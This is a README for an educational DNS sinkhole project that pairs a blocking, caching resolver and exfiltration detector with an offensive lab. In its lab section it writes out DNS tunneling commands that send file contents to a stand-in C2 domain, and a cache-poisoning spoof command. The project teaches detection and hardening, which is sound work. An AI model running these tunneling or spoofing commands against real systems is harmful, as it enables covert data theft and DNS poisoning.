# DNS Sinkhole (Pi-hole style) + Offensive DNS Lab

A DNS resolver that blocks ad, tracker, and malware domains from public
blocklists, caches answers, forwards upstream over plain DNS or DNS-over-HTTPS,
logs every query to SQLite, and streams live stats to a web dashboard. It ships
with a matching offensive lab: a DNS tunneling/exfiltration client and a
cache-poisoning race demo that target your own resolver, so the defensive
detector can be watched catching a real attack.

> **Scope and ethics.** This project is for **educational, defensive and
> offensive** security learning. Point clients at the resolver and run the
> offensive tools **only against machines, resolvers, or lab environments you
> own or are explicitly authorized to test**. The attack tools refuse non-lab
> (public) targets unless you pass an explicit opt-in flag. You are responsible
> for complying with the laws and policies that apply to you.

## Screenshots

Live dashboard blocking ad/tracker domains, with the query feed, disposition
donut, cache-hit count, and top-blocked list:

![Dashboard blocking ads and trackers with a live query feed](assets/dashboard-overview.png)

The offensive tunneling client running against the resolver: long base32 `TXT`
queries stream into the feed and the exfil detector fires `dns-exfil` alerts:

![Dashboard showing DNS tunneling queries and exfil alerts](assets/dashboard-alerts.png)

## Features

- **Recursive forwarding resolver** on UDP and TCP, built on
  [`dnslib`](https://github.com/paulc/dnslib).
- **Domain blocking** from hosts-format and plain-domain blocklists, with
  `*.wildcard` entries (domain + all subdomains) and an allowlist that always
  wins. Blocked names answer with `0.0.0.0` / `::` (null mode) or `NXDOMAIN`.
- **TTL-aware LRU cache** keyed by `(name, qtype)`; cached answers are restamped
  with the client's transaction id and a decremented TTL.
- **Upstream choice**: plain UDP/TCP forwarding with failover, or DNS-over-HTTPS
  (RFC 8484) so the resolver's own lookups are encrypted (Pi-hole + cloudflared
  style).
- **Blocklist updater** that fetches and compiles public lists (StevenBlack,
  AdGuard) into one deduplicated file. The bundled starter list works offline.
- **SQLite query log + stats**: block rate, cache behavior, top blocked/queried
  domains, top clients, and alerts.
- **DNS-exfiltration detector**: flags tunneling by encoded-label entropy,
  subdomain fan-out, and payload-qtype floods.
- **Two interfaces**: an argparse CLI and a Flask + Socket.IO live dashboard.
- **Offensive lab (own resolver only)**: a DNS tunneling/exfil client and a
  cache-poisoning race demo, both guarded to lab targets.

## Architecture

```text
project007/
|-- core/         # config, dnslib message helpers, and the resolver pipeline
|-- filtering/    # blocklist matching + public-list updater
|-- cache/        # TTL-aware LRU for upstream answers
|-- upstream/     # plain UDP/TCP forwarding + DNS-over-HTTPS
|-- detect/       # DNS-tunneling / exfiltration heuristics
|-- storage/      # SQLite query log and stats aggregation
|-- server/       # asyncio UDP + TCP listener
|-- offensive/    # lab tools: tunnel client, spoof demo, lab-target guard
|-- ui/           # Flask + Socket.IO dashboard (templates + static)
|-- dns_sinkhole.py  # engine assembly (config -> store -> resolver -> listener)
|-- cli.py           # run | query | stats | blocklist update | attack
|-- blocklists/      # bundled starter list + remote source URLs
|-- evals/           # detection precision/recall eval + labelled corpus
|-- samples/         # scripted end-to-end demo
`-- tests/           # pytest gate suite
```

Data flow for one query: `server/listener.py` hands the raw bytes to
`core/resolver.py`, which runs the exfil detector, checks the allowlist and
blocklist, then the cache, then forwards upstream on a miss. Every query is
written to `storage/store.py` and fanned out as an event; the CLI prints it and
the dashboard streams it. The resolver owns no sockets, so the listener, the
scripted demo, and the tests all drive the same code path.

### Latent vs deterministic

Everything here is deterministic. There is no LLM in the request path: blocking,
caching, forwarding, and detection are same-input-same-output code, which is why
the whole thing is covered by fast gate tests plus a precision/recall eval
rather than model-graded checks.

## Installation

Requires Python 3.11+.

```bash
python3 -m venv .venv
. .venv/bin/activate
pip install -r requirements.txt          # runtime
pip install -r requirements-dev.txt       # + tests and screenshot tooling
```

## Usage

### Run the resolver

```bash
python cli.py run                        # 127.0.0.1:5353, plain upstream
python cli.py run --doh                  # encrypt upstream over DNS-over-HTTPS
python cli.py run --upstream 9.9.9.9 --upstream 1.1.1.1
python cli.py run --block-mode nxdomain  # reply NXDOMAIN instead of 0.0.0.0
python cli.py run --allow stats.example.com --blocklist blocklists/compiled.txt
```

Point a client at it and test with `dig`:

```bash
dig @127.0.0.1 -p 5353 ads.doubleclick.net    # -> 0.0.0.0 (blocked)
dig @127.0.0.1 -p 5353 example.com            # -> real answer (forwarded)
dig @127.0.0.1 -p 5353 example.com            # -> served from cache, faster
```

Or use the built-in query tool and the stats view:

```bash
python cli.py query ads.doubleclick.net
python cli.py stats
```

### Update blocklists

```bash
python cli.py blocklist update      # fetch sources -> blocklists/compiled.txt
python cli.py run --blocklist blocklists/compiled.txt
```

### Dashboard

```bash
python ui/app.py                    # http://127.0.0.1:5000
```

Override the resolver bind with `SINK_HOST` / `SINK_PORT` and the dashboard bind
with `DASH_HOST` / `DASH_PORT`.

### Scripted demo

```bash
python samples/demo_run.py
```

Starts the resolver, blocks an ad domain, shows a cache hit beating an upstream
lookup, fires the tunneling client, and prints the resulting stats and alert.

## Serving real clients on port 53

Port 53 needs privileges. The clean way is to run the sinkhole unprivileged on
5353 and redirect 53 to it (run these yourself; they need `sudo`):

```bash
sudo iptables -t nat -A PREROUTING -p udp --dport 53 -j REDIRECT --to-ports 5353
sudo iptables -t nat -A PREROUTING -p tcp --dport 53 -j REDIRECT --to-ports 5353
```

Then set a client's DNS to this host. To bind 53 directly instead, run
`sudo python cli.py run --host 0.0.0.0 --port 53`.

## Offensive lab (own resolver only)

Both tools default to lab targets (loopback / RFC 1918) and refuse public hosts
unless you pass `--i-understand-lab`. See `offensive/guard.py`.

### DNS tunneling / exfiltration

Encodes bytes into base32 subdomain labels and sends them as DNS queries. Run it
at the sinkhole and the detector fires:

```bash
python cli.py run &                                  # detector watching
python cli.py attack tunnel --domain c2.exfil.example --data "secret payload"
python cli.py attack tunnel --domain c2.exfil.example --file /etc/hostname
python cli.py stats                                  # see the dns-exfil alert
```

### Cache-poisoning race demo

Demonstrates the Kaminsky-style off-path race: while the resolver waits for the
real answer, forged responses with guessed transaction ids try to land first.

```bash
python cli.py attack spoof --target victim.example --spoof-ip 6.6.6.6 --attempts 500
```

It also prints the success probability with and without source-port
randomization, which is the whole point:

- **Fixed source port**: search space is the 16-bit transaction id, so a few
  hundred forgeries have a real chance.
- **Randomized source port** (what this resolver relies on via the OS): the
  space is id x port (about 2^32), which crushes the odds.

Defenses this project relies on or documents: OS **source-port randomization**,
**0x20** query-name case encoding, and **DNSSEC** validation upstream.

## How detection works

`detect/exfil.py` keeps a per-registered-domain sliding window (60s) and flags a
query when any signal trips:

1. **Encoded label**: a subdomain label longer than 40 chars with Shannon
   entropy above 3.7 bits/char (base32/base64/hex payload, not a real hostname).
2. **Subdomain fan-out**: more than 20 distinct subdomains under one registered
   domain in the window.
3. **Payload flood**: more than 40 queries to one domain in the window using
   `TXT` / `NULL` / `CNAME`.

Thresholds live in `core/config.py::DetectConfig`.

## Tests and evals

Gate tests are deterministic, offline, and run in about a second:

```bash
python -m pytest -q
```

They cover blocklist parsing/matching, cache TTL and LRU, message building,
the resolver pipeline, upstream forwarding and DoH (mocked), the SQLite store,
the exfil detector, the offensive encode/decode round-trip and lab guard, and a
live UDP listener round-trip.

The detection eval scores precision/recall on a seeded labelled corpus and fails
under threshold (recall >= 0.95, precision >= 0.90):

```bash
python -m evals.run_detection
```

Current run: 560 samples, precision 1.00, recall 1.00 (the scored dataset is
written to `evals/corpus/dataset.jsonl`).

> If your shell has a `PYTHONPATH` exported by another toolchain, prefix the
> test/eval commands with `PYTHONPATH=` so the venv resolves cleanly.

## What this demonstrates

The DNS protocol end to end (wire parsing, question/answer, TTLs, TCP framing,
truncation fallback), low-level UDP/TCP networking with asyncio, a real caching
and filtering resolver, encrypted upstreams (DoH), a practical security tool, and
the offensive side of DNS (tunneling exfiltration and cache poisoning) paired
with the detection and hardening that stop them.
